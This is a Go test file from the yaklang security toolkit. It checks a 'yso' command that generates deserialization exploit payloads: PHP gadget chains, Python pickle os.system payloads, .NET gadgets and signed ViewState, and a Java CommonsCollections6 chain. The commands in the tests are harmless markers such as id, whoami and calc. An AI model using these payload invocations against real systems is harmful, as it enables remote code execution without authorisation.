package yakcmds

import (
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/yaklang/yaklang/common/gadget"
	"github.com/yaklang/yaklang/common/gadget/dotnet"
	"github.com/yaklang/yaklang/common/gadget/php"
	"github.com/yaklang/yaklang/common/gadget/pickle"
)

// realYsoProviders is the Stage 2 wiring used by production createYsoCommand.
func realYsoProviders() []gadget.Provider {
	return []gadget.Provider{
		php.NewProvider(),
		pickle.NewProvider(),
		dotnet.NewProvider(),
	}
}

func TestYsoRealProviderList(t *testing.T) {
	providers := realYsoProviders()

	cases := map[string]string{
		"php":    "php: 56 gadgets",
		"python": "python: 6 gadgets",
		"dotnet": "dotnet: 12 gadgets",
	}
	for lang, want := range cases {
		out, err := runYsoTestCommand(t, providers, lang, "--list")
		if err != nil {
			t.Fatalf("%s --list failed: %v", lang, err)
		}
		if !strings.Contains(out, want) {
			t.Fatalf("%s --list missing %q:\n%s", lang, want, out)
		}
	}
}

func TestYsoRealPHPGeneration(t *testing.T) {
	providers := realYsoProviders()

	// Canonical name + flags.
	out, err := runYsoTestCommand(t, providers,
		"php", "--chain", "LaravelRCE1", "--func", "system", "--param", "id")
	if err != nil {
		t.Fatalf("php flags generation failed: %v", err)
	}
	for _, want := range []string{"O:", "system", "id"} {
		if !strings.Contains(out, want) {
			t.Fatalf("php payload missing %q: %q", want, out)
		}
	}

	// Forgiving alias + positional fallback.
	out2, err := runYsoTestCommand(t, providers, "php", "Laravel/RCE1", "system", "whoami")
	if err != nil {
		t.Fatalf("php alias generation failed: %v", err)
	}
	if !strings.Contains(out2, "whoami") {
		t.Fatalf("php alias payload missing command: %q", out2)
	}

	// Timestamp chain with fixed timestamp must be reproducible.
	fwArgs := []string{"php", "--chain", "MonologFW1", "--remote-path", "/tmp/x", "--data", "hello", "--timestamp", "1700000000"}
	out3, err := runYsoTestCommand(t, providers, fwArgs...)
	if err != nil {
		t.Fatalf("MonologFW1 generation failed: %v", err)
	}
	out4, err := runYsoTestCommand(t, providers, fwArgs...)
	if err != nil {
		t.Fatalf("MonologFW1 second generation failed: %v", err)
	}
	if out3 != out4 {
		t.Fatalf("MonologFW1 with fixed timestamp is not deterministic")
	}
}

func TestYsoRealPythonGeneration(t *testing.T) {
	providers := realYsoProviders()

	out, err := runYsoTestCommand(t, providers, "python", "--gadget", "CreateOSSystem", "--cmd", "id")
	if err != nil {
		t.Fatalf("python preset generation failed: %v", err)
	}
	for _, want := range []string{"posix", "system", "id"} {
		if !strings.Contains(out, want) {
			t.Fatalf("python payload missing %q: %q", want, out)
		}
	}

	custom, err := runYsoTestCommand(t, providers, "pickle", "--gadget", "custom", "--module", "os", "--attr", "system", "--arg", "id")
	if err != nil {
		t.Fatalf("python custom generation failed: %v", err)
	}
	if !strings.Contains(custom, "os") || !strings.Contains(custom, "system") {
		t.Fatalf("python custom payload unexpected: %q", custom)
	}

	disasm, err := runYsoTestCommand(t, providers, "python", "--gadget", "CreateOSSystem", "--cmd", "id", "--disasm")
	if err != nil {
		t.Fatalf("python disassembly failed: %v", err)
	}
	if !strings.Contains(disasm, "GLOBAL") || !strings.Contains(disasm, "REDUCE") {
		t.Fatalf("python disassembly missing opcodes: %q", disasm)
	}

	// Repeated --arg values must be preserved verbatim (no comma splitting).
	verbatim, err := runYsoTestCommand(t, providers,
		"python", "--gadget", "custom", "--module", "os", "--attr", "system",
		"--arg", "a,b", "--arg", " c ", "--disasm")
	if err != nil {
		t.Fatalf("python custom verbatim args failed: %v", err)
	}
	if !strings.Contains(verbatim, "a,b") || !strings.Contains(verbatim, " c ") {
		t.Fatalf("python custom args were rewritten: %q", verbatim)
	}
}

func TestYsoRealDotnetGeneration(t *testing.T) {
	providers := realYsoProviders()

	// Legacy Create<Name> alias + flags.
	out, err := runYsoTestCommand(t, providers,
		"dotnet", "--gadget", "CreateTypeConfuseDelegate", "--program", "cmd", "--args", "/c calc", "--formatter", "BinaryFormatter")
	if err != nil {
		t.Fatalf("dotnet binary generation failed: %v", err)
	}
	if len(out) == 0 || !strings.Contains(out, "calc") {
		t.Fatalf("dotnet binary payload unexpected (len=%d)", len(out))
	}

	// Formatter as trailing positional argument (legacy calling convention).
	soap, err := runYsoTestCommand(t, providers, "dotnet", "CreateDataSet", "cmd", "/c whoami", "SOAPFormatter")
	if err != nil {
		t.Fatalf("dotnet positional SOAP formatter failed: %v", err)
	}
	if !strings.Contains(soap, "SOAP-ENV:Envelope") {
		t.Fatalf("dotnet payload is not SOAP: %q", soap[:min(len(soap), 120)])
	}

	// JSONFormatter.
	jsonOut, err := runYsoTestCommand(t, providers,
		"dotnet", "--gadget", "ObjectDataProvider", "--program", "cmd", "--args", "/c calc", "--formatter", "JSONFormatter")
	if err != nil {
		t.Fatalf("dotnet JSON generation failed: %v", err)
	}
	var decoded any
	if err := json.Unmarshal([]byte(jsonOut), &decoded); err != nil {
		t.Fatalf("dotnet JSON payload invalid: %v", err)
	}

	// Unsupported formatter must fail.
	if _, err := runYsoTestCommand(t, providers,
		"dotnet", "--gadget", "CreateTypeConfuseDelegate", "--program", "cmd", "--formatter", "SOAPFormatterWithExceptions"); err == nil {
		t.Fatal("dotnet unsupported formatter should fail")
	}
}

func TestYsoRealFormatsAndLegacyJava(t *testing.T) {
	providers := realYsoProviders()

	raw, err := runYsoTestCommand(t, providers, "python", "--gadget", "CreateOSSystem", "--cmd", "id")
	if err != nil {
		t.Fatalf("raw generation failed: %v", err)
	}
	b64, err := runYsoTestCommand(t, providers, "python", "--gadget", "CreateOSSystem", "--cmd", "id", "--format", "base64")
	if err != nil {
		t.Fatalf("base64 generation failed: %v", err)
	}
	decoded, err := base64.StdEncoding.DecodeString(strings.TrimSpace(b64))
	if err != nil {
		t.Fatalf("base64 output invalid: %v", err)
	}
	if string(decoded) != raw {
		t.Fatal("base64 decoded payload differs from raw payload")
	}

	hexOut, err := runYsoTestCommand(t, providers, "python", "--gadget", "CreateOSSystem", "--cmd", "id", "--format", "hex")
	if err != nil {
		t.Fatalf("hex generation failed: %v", err)
	}
	if len(strings.TrimSpace(hexOut)) == 0 || len(strings.TrimSpace(hexOut))%2 != 0 {
		t.Fatalf("hex output invalid: %q", hexOut)
	}

	// Old Java top-level positional invocation must remain functional.
	javaOut, err := runYsoTestCommand(t, providers, "-b", "CommonsCollections6", "raw_cmd", "cmd:whoami")
	if err != nil {
		t.Fatalf("legacy java invocation failed: %v", err)
	}
	if _, err := base64.StdEncoding.DecodeString(strings.TrimSpace(javaOut)); err != nil {
		t.Fatalf("legacy java output is not base64: %v", err)
	}
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

func TestYsoRealDotnetDataFlags(t *testing.T) {
	providers := realYsoProviders()

	dataOut, err := runYsoTestCommand(t, providers,
		"dotnet", "--gadget", "CreateDataSetXMLDiffGram", "--data", "hello")
	if err != nil {
		t.Fatalf("dotnet --data failed: %v", err)
	}
	wantInner := base64.StdEncoding.EncodeToString([]byte("hello"))
	if !strings.Contains(dataOut, wantInner) {
		t.Fatalf("dotnet --data payload missing base64 inner payload %q", wantInner)
	}

	dir := t.TempDir()
	dataFile := filepath.Join(dir, "inner.bin")
	if err := os.WriteFile(dataFile, []byte("from-file"), 0o644); err != nil {
		t.Fatal(err)
	}
	fileOut, err := runYsoTestCommand(t, providers,
		"dotnet", "--gadget", "CreateDataSetXMLDiffGram", "--data-file", dataFile)
	if err != nil {
		t.Fatalf("dotnet --data-file failed: %v", err)
	}
	wantFileInner := base64.StdEncoding.EncodeToString([]byte("from-file"))
	if !strings.Contains(fileOut, wantFileInner) {
		t.Fatalf("dotnet --data-file payload missing base64 inner payload %q", wantFileInner)
	}
}

func TestYsoRealViewStateOutput(t *testing.T) {
	providers := realYsoProviders()
	const (
		validationKey = "00112233445566778899aabbccddeeff"
		generator     = "12345678"
	)
	baseArgs := []string{
		"dotnet", "--gadget", "CreateTypeConfuseDelegate",
		"--program", "cmd", "--args", "/c calc",
		"--validation-key", validationKey, "--generator", generator,
	}

	raw, err := runYsoTestCommand(t, providers, baseArgs...)
	if err != nil {
		t.Fatalf("viewstate raw failed: %v", err)
	}
	if !strings.HasSuffix(raw, "\n") {
		t.Fatalf("viewstate raw output must end with a newline, got %q", tail(raw, 8))
	}
	if _, err := base64.StdEncoding.DecodeString(strings.TrimSpace(raw)); err != nil {
		t.Fatalf("viewstate raw output is not base64: %v", err)
	}

	// -b / --format base64 must not double-encode the already-base64 ViewState.
	b64Args := append(append([]string{}, baseArgs...), "--base64")
	b64Out, err := runYsoTestCommand(t, providers, b64Args...)
	if err != nil {
		t.Fatalf("viewstate base64 failed: %v", err)
	}
	if b64Out != raw {
		t.Fatalf("viewstate -b double-encoded output:\nraw=%q\nb64=%q", raw, b64Out)
	}

	// --format hex encodes the base64 text representation.
	hexArgs := append(append([]string{}, baseArgs...), "--format", "hex")
	hexOut, err := runYsoTestCommand(t, providers, hexArgs...)
	if err != nil {
		t.Fatalf("viewstate hex failed: %v", err)
	}
	decodedHex, err := hex.DecodeString(strings.TrimSpace(hexOut))
	if err != nil {
		t.Fatalf("viewstate hex output invalid: %v", err)
	}
	if string(decodedHex) != strings.TrimSpace(raw) {
		t.Fatalf("viewstate hex does not decode to base64 text")
	}

	// --validation-alg sha1 must affect legacy MAC mode.
	sha1Args := append(append([]string{}, baseArgs...), "--validation-alg", "sha1")
	sha1Out, err := runYsoTestCommand(t, providers, sha1Args...)
	if err != nil {
		t.Fatalf("viewstate sha1 failed: %v", err)
	}
	if sha1Out == raw {
		t.Fatal("legacy --validation-alg sha1 did not change the signature")
	}
	if _, err := base64.StdEncoding.DecodeString(strings.TrimSpace(sha1Out)); err != nil {
		t.Fatalf("viewstate sha1 output is not base64: %v", err)
	}

	// -o writes the same representation as stdout.
	outFile := filepath.Join(t.TempDir(), "viewstate.txt")
	if _, err := runYsoTestCommand(t, providers, append(append([]string{}, baseArgs...), "-o", outFile)...); err != nil {
		t.Fatalf("viewstate -o failed: %v", err)
	}
	written, err := os.ReadFile(outFile)
	if err != nil {
		t.Fatal(err)
	}
	if string(written) != raw {
		t.Fatalf("viewstate -o content differs from stdout")
	}
}

func tail(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[len(s)-n:]
}
